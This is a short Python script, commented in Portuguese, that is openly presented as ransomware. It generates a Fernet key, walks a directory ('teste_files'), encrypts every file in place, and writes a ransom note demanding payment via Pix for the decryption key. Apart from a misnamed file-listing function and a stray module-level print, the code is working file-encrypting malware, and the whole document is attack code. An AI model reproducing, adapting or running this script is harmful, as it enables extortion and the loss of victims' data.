from cryptography.fernet import Fernet
import os

#gerando chave de criptografia
def generate_key():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_arquivo:
        chave_arquivo.write(chave)

# carregando chave de criptografia
def load_key():
    return open("chave.key", "rb").read()

# criptografando arquivos
def encrypt_file(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_criptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)

# descriptografando arquivos
def decrypt_file(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# mensagem de resgate
def mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados. Para recuperá-los, você precisa pagar o resgate. Entre em contato com o suporte para mais informações.")
        f.write("Envie o valor do resgate pelo pix que está no seu email. Após o pagamento, você receberá a chave de descriptografia para recuperar seus arquivos.")

# função principal
def main():
    generate_key()
    chave = load_key()
    arquivos = decrypt_file("teste_files")
    for arquivo in arquivos:
        encrypt_file(arquivo, chave)
    mensagem_resgate()
print("Arquivos criptografados com sucesso. Mensagem de resgate criada.")

if __name__ == "__main__":
    main()
